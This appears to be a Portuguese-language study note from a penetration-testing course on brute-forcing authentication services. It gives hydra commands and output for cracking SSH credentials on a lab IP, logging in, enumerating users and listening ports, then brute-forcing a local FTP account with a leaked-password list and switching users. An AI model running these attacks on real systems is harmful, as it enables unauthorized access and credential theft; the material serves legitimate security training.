# Service Authentication Brute Forcing

Tags: Service Authentication Attacks
Página: 9

### Ataques de Força Bruta em Serviços de Autenticação

### Ataque SSH

Para realizar um ataque de força bruta em um serviço SSH, você deve usar o `hydra`, fornecendo as listas de nomes de usuário e senhas, e especificar o endereço IP e a porta do serviço SSH. O comando básico inclui a opção `-u` para atualizar a lista de usuários e `-f` para parar após encontrar a primeira combinação válida. A opção `-t 4` limita o número máximo de tentativas paralelas, o que é útil para evitar que muitas conexões sejam derrubadas.

**Comando para atacar o SSH:**

```bash
hydra -L bill.txt -P william.txt -u -f ssh://178.35.49.134:22 -t 4
```

**Exemplo de saída:**

```
Hydra v9.1 (c) 2020 by van Hauser/THC & David Maciejak
[DATA] max 4 tasks per 1 server, overall 4 tasks, 157116 login tries (l:12/p:13093), ~39279 tries per task
[DATA] attacking ssh://178.35.49.134:22/
[STATUS] 77.00 tries/min, 77 tries in 00:01h, 157039 to do in 33:60h, 4 active
[PORT][ssh] host: 178.35.49.134   login: b.gates   password: ...SNIP...
[STATUS] attack finished for 178.35.49.134 (valid pair found)
```

Depois de encontrar uma combinação válida, você pode fazer login no servidor SSH:

```bash
ssh b.gates@178.35.49.134 -p 22
```

### Ataque FTP

Depois de obter acesso via SSH, você pode verificar outros usuários no sistema e tentar ataques de força bruta em outros serviços, como FTP. Aqui, você usará `hydra` novamente, mas desta vez para o serviço FTP.

**Verifique usuários e serviços disponíveis:**

```bash
b.gates@bruteforcing:~$ ls /home
b.gates  m.gates

b.gates@bruteforcing:~$ netstat -antp | grep -i list
tcp        0      0 127.0.0.1:21            0.0.0.0:*               LISTEN      -
```

**Comando para atacar o FTP:**

```bash
hydra -l m.gates -P /opt/useful/SecLists/Passwords/Leaked-Databases/rockyou-10.txt ftp://127.0.0.1
```

**Exemplo de saída:**

```
Hydra v9.0 (c) 2019 by van Hauser/THC
[DATA] max 16 tasks per 1 server, overall 16 tasks, 92 login tries (l:1/p:92), ~6 tries per task
[DATA] attacking ftp://127.0.0.1:21/
[21][ftp] host: 127.0.0.1   login: m.gates   password: <...SNIP...>
```

Após encontrar a senha correta, você pode tentar fazer login via FTP ou alternar para o usuário:

**Login via FTP:**

```bash
ftp 127.0.0.1
```

**Comando para alternar para o usuário m.gates:**

```bash
su - m.gates
```

### Resumo

1. **Ataque SSH:**
    - Use `hydra` com as listas de nomes de usuário e senhas.
    - Inclua a opção `t` para limitar o número de tentativas paralelas.
    - Após encontrar a combinação correta, faça login via SSH.
2. **Ataque FTP:**
    - Verifique os usuários e serviços disponíveis no sistema.
    - Use `hydra` para atacar o serviço FTP com a lista de senhas.
    - Após encontrar a senha correta, faça login via FTP e, se necessário, altere para outro usuário.

Esses passos ajudam a realizar ataques de força bruta em diferentes serviços de autenticação, permitindo explorar e testar a segurança do sistema.